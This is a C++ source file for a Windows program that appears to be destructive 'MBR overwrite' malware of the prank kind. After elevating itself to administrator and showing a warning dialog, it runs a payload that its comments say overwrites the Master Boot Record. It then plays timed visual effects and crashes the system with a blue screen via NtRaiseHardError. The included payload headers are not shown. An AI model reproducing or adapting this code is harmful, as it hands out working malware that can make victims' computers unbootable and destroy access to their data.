#ifndef WINVER
#define WINVER 0x0601
#endif

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif

#include "payload0.hpp"
#include "payload1.hpp"
#include "payload2.hpp"
#include "payload3.hpp"
#include "payload4.hpp"
#include "payload5.hpp"
#include <windows.h>
#include <shellapi.h>
#include <atomic>
#include <thread>

namespace {
    using PfnRtlAdjustPrivilege = long(__stdcall*)(
        unsigned long Privilege,
        unsigned char Enable,
        unsigned char CurrentThread,
        unsigned char* Enabled
        );

    using PfnNtRaiseHardError = long(__stdcall*)(
        long ErrorStatus,
        unsigned long NumberOfParameters,
        unsigned long UnicodeStringParameterMask,
        ULONG_PTR* Parameters,
        unsigned long ValidResponseOption,
        unsigned long* Response
        );

    constexpr unsigned long kSeShutdownPrivilege = 19;
    constexpr unsigned long kOptionShutdownSystem = 6;
    constexpr long kStatusAssertionFailure = static_cast<long>(0xC0000420L);
    constexpr DWORD kPayloadDurationMs = 30000;

    bool IsProcessElevated() {
        BOOL isElevated = FALSE;
        HANDLE hToken = nullptr;

        if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
            TOKEN_ELEVATION elevation{};
            DWORD returnLength = 0;
            if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &returnLength)) {
                isElevated = (elevation.TokenIsElevated != 0) ? TRUE : FALSE;
            }
            CloseHandle(hToken);
        }

        return isElevated == TRUE;
    }

    bool RelaunchAsAdmin(LPCWSTR lpCmdLine) {
        wchar_t exePath[MAX_PATH]{};
        if (GetModuleFileNameW(nullptr, exePath, MAX_PATH) == 0) {
            return false;
        }

        SHELLEXECUTEINFOW sei{};
        sei.cbSize = sizeof(sei);
        sei.fMask = SEE_MASK_NOCLOSEPROCESS;
        sei.hwnd = nullptr;
        sei.lpVerb = L"runas";
        sei.lpFile = exePath;
        sei.lpParameters = (lpCmdLine && lpCmdLine[0] != L'\0') ? lpCmdLine : nullptr;
        sei.nShow = SW_SHOWNORMAL;

        return ShellExecuteExW(&sei) == TRUE;
    }

    void RunControlledPayload(void (*payloadFn)(const std::atomic<bool>*), DWORD runMs, std::atomic<bool>& stopFlag) {
        if (!payloadFn || stopFlag.load()) {
            return;
        }

        std::thread worker(payloadFn, &stopFlag);
        ULONGLONG startTick = GetTickCount64();

        while (!stopFlag.load() && (GetTickCount64() - startTick) < runMs) {
            if ((GetAsyncKeyState(VK_ESCAPE) & 0x8000) != 0) {
                stopFlag.store(true);
                break;
            }
            Sleep(50);
        }

        stopFlag.store(true);
        if (worker.joinable()) {
            worker.join();
        }
    }

    bool IsEscapeDown() {
        return (GetAsyncKeyState(VK_ESCAPE) & 0x8000) != 0;
    }

    void TriggerBlueScreen() {
        HMODULE hNtDll = GetModuleHandleW(L"ntdll.dll");
        if (!hNtDll) {
            hNtDll = LoadLibraryW(L"ntdll.dll");
        }
        if (!hNtDll) {
            return;
        }

        auto pfnRtlAdjustPrivilege = reinterpret_cast<PfnRtlAdjustPrivilege>(
            GetProcAddress(hNtDll, "RtlAdjustPrivilege")
            );
        auto pfnNtRaiseHardError = reinterpret_cast<PfnNtRaiseHardError>(
            GetProcAddress(hNtDll, "NtRaiseHardError")
            );

        if (!pfnRtlAdjustPrivilege || !pfnNtRaiseHardError) {
            return;
        }

        unsigned char wasEnabled = 0;
        pfnRtlAdjustPrivilege(kSeShutdownPrivilege, 1, 0, &wasEnabled);

        unsigned long response = 0;
        ULONG_PTR params[1] = { 0 };
        pfnNtRaiseHardError(
            kStatusAssertionFailure,
            0,
            0,
            params,
            kOptionShutdownSystem,
            &response
        );
    }
} // namespace

int WINAPI wWinMain(
    _In_ HINSTANCE hInstance,
    _In_opt_ HINSTANCE hPrevInstance,
    _In_ LPWSTR lpCmdLine,
    _In_ int nShowCmd
) {
    (void)hInstance;
    (void)hPrevInstance;
    (void)nShowCmd;

    if (!IsProcessElevated()) {
        RelaunchAsAdmin(lpCmdLine);
        return 0;
    }

    const int choice = MessageBoxA(
        nullptr,
        "Warning: This program contains flashing lights, intense visual effects, "
        "this program will overwrite MBR and trigger a BSOD. Only run in a safe test environment. Continue?",
        "Warning",
        MB_OKCANCEL | MB_ICONWARNING | MB_DEFBUTTON2
    );

    if (choice != IDOK) {
        return 0;
    }

    Sleep(300);

    std::atomic<bool> stopPayload{ false };

    // 0. Write MBR & Stage 2 payload first
    RunControlledPayload(runpayload0, 10000, stopPayload);

    // 1. Run payload1 (30s)
    if (!IsEscapeDown()) {
        Sleep(250);
        stopPayload.store(false);
        RunControlledPayload(runpayload1, kPayloadDurationMs, stopPayload);
    }

    // 2. Run payload2 (30s)
    if (!IsEscapeDown()) {
        Sleep(250);
        stopPayload.store(false);
        RunControlledPayload(runpayload2, kPayloadDurationMs, stopPayload);
    }

    // 3. Run payload3 (30s)
    if (!IsEscapeDown()) {
        Sleep(250);
        stopPayload.store(false);
        RunControlledPayload(runpayload3, kPayloadDurationMs, stopPayload);
    }

    // 4. Run payload4 (30s)
    if (!IsEscapeDown()) {
        Sleep(250);
        stopPayload.store(false);
        RunControlledPayload(runpayload4, kPayloadDurationMs, stopPayload);
    }

    // 5. Run payload5 (30s)
    if (!IsEscapeDown()) {
        Sleep(250);
        stopPayload.store(false);
        RunControlledPayload(runpayload5, kPayloadDurationMs, stopPayload);
    }

    // 6. Trigger BSOD after payload5 finishes (unless Escape is held)
    if (!IsEscapeDown()) {
        Sleep(250);
        TriggerBlueScreen();
    }

    return 0;
}